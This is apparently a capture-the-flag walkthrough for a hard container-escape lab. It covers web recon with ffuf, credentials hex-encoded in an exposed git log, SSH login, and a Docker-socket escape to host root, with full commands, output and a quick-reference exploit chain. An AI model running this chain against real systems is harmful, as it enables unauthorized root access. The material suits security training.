Challenge: SecureCorp Container Escape Lab
Difficulty: Hard
Category: Web Recon + Credential Decoding + Container Escape

🚀 Step-by-Step Exploitation

🔹 Step 1 — Web Application Reconnaissance
1.1 Access the portal:
http://192.168.25.139/

1.2 Explore available pages:
- /index.php (Dashboard)
- /logs.php (System Logs)
- /config.php (Configuration) → Hint: "Credentials managed via git commit history"
- /api/status.php (JSON status endpoint)
- /auth.php (Login form)

💡 Note: config.php mentions legacy auth using git commit hashes

🔹 Step 2 — Discover Exposed Git Repository
2.1 Directory enumeration:
ffuf -u http://192.168.25.139/FUZZ -w /usr/share/wordlists/dirb/common.txt

2.2 Discover hidden path:
/.git/logs/HEAD

2.3 Retrieve git log:
curl -s http://192.168.25.139/.git/logs/HEAD

2.4 Response:
0000000000000000000000000000000000000000 a1b2c3d4... clone: initial repo setup
a1b2c3d4... b2c3d4e5... commit: add auth module
4465764f70733a506970656c696e6523343536 646576757365723a446576557365724032303235 commit: hash for user validation
646576757365723a446576557365724032303235 5465737465723a42756748756e74657221303037 commit: password hash sync for legacy auth
6f87b3998c3beb65272f7dcd443fe013 496e7465726e3a57656c636f6d65313233 commit: finalize staging config

🎯 Critical Insight: The 32+ character hex strings are NOT git commits or MD5 — they are ASCII text encoded in hexadecimal.

🔹 Step 3 — Decode Hex-Encoded Credentials
3.1 Recognize pattern: Even-length hex strings → ASCII encoding

3.2 Decode using xxd:
# Decode username hash
echo -n "646576757365723a446576557365724032303235" | xxd -r -p
# Output: devuser:DevUser@2025

# Decode password hash
echo -n "5465737465723a42756748756e74657221303037" | xxd -r -p
# Output: Tester:BugHunter!007

# Decode additional creds for verification
echo -n "496e7465726e3a57656c636f6d65313233" | xxd -r -p
# Output: Intern:Welcome123

✅ Credentials recovered:
Primary SSH Account:
  Username: devuser
  Password: DevUser@2025

Alternative accounts (decoys/backup):
  Tester:BugHunter!007
  Intern:Welcome123
  DevOps:Pipeline#456

🔹 Step 4 — Gain SSH Access
4.1 Connect to target:
ssh devuser@192.168.25.139
Password: DevUser@2025

4.2 Verify access:
$ whoami
devuser

$ id
uid=1001(devuser) gid=1001(devuser) groups=1001(devuser),135(docker)

⚠️ IMPORTANT: Ensure 'docker' group is present. If not, run: newgrp docker

🔹 Step 5 — Detect Container Environment
5.1 Check root filesystem:
ls -la /

5.2 Response includes:
.dockerenv

✅ Confirmation: You are inside a Docker container.

🔹 Step 6 — Discover Exposed Docker Socket
6.1 Check hints in user home directory:
cat ~/README.txt
# Output mentions: "container runtime mounted at /custom/containerd/"

6.2 Enumerate the custom path:
ls -la /custom/containerd/
# Output: lrwxrwxrwx ... containerd.sock -> /var/run/docker.sock

6.3 Alternative: Find all socket-related files:
find / -name "*.sock" \( -type s -o -type l \) 2>/dev/null
# Output includes: /run/docker.sock AND /custom/containerd/containerd.sock

⚠️ NOTE: `mount | grep sock` will NOT show symlinks - use ls or find instead

6.4 Verify group access:
id
# Ensure 'docker' group is present

🎯 Critical Finding: Docker daemon socket is accessible. Since devuser is in the docker group, they can control the Docker daemon and escape to the host.

🔹 Step 7 — Obtain Docker CLI Binary (If Not Available)
7.1 Download static docker binary:
wget https://download.docker.com/linux/static/stable/x86_64/docker-24.0.7.tgz -O /tmp/docker.tgz

7.2 Extract:
tar -xvzf /tmp/docker.tgz -C /tmp/

7.3 Verify:
/tmp/docker/docker --version

🔹 Step 8 — Connect to Host Docker Daemon
8.1 Test socket connection:
docker -H unix:///custom/containerd/containerd.sock images

# OR use default socket (also works):
docker ps

8.2 Response:
REPOSITORY    TAG       IMAGE ID       CREATED       SIZE
ubuntu        latest    abc123...      2 weeks ago   77MB

✅ Success: You now control the host Docker daemon.

🔹 Step 9 — Escape Container to Host
9.1 Mount host filesystem and chroot:
docker run -v /:/mnt --rm -it ubuntu chroot /mnt bash

9.2 Verify root access:
# whoami
root

# id
uid=0(root) gid=0(root) groups=0(root)

🔹 Step 10 — Retrieve Flag
10.1 Navigate to flag location:
cd /root/flag

10.2 Read flag:
cat flag.txt

10.3 Response:
flag{c0nt4in3r_3sc4p3_r0ot}

🏁 Final Flag: flag{c0nt4in3r_3sc4p3_r0ot}

📋 Quick Reference: Full Exploit Chain

```bash
# 1. Web Recon
ffuf -u http://192.168.25.139/FUZZ -w /usr/share/wordlists/dirb/common.txt

# 2. Git Log Extraction
curl -s http://192.168.25.139/.git/logs/HEAD

# 3. Hex Decode
echo -n "646576757365723a446576557365724032303235" | xxd -r -p
# devuser:DevUser@2025

# 4. SSH Access
ssh devuser@192.168.25.139  # Password: DevUser@2025

# 5. Container Detection
ls -la /  # Look for .dockerenv

# 6. Docker Socket Discovery
ls -la /custom/containerd/

# 7. Verify Docker Group
id  # Must show: groups=...,135(docker)

# 8. Container Escape
docker run -v /:/mnt --rm -it ubuntu chroot /mnt bash

# 9. Get Flag
cat /root/flag.txt  # flag{c0nt4in3r_3sc4p3_r0ot}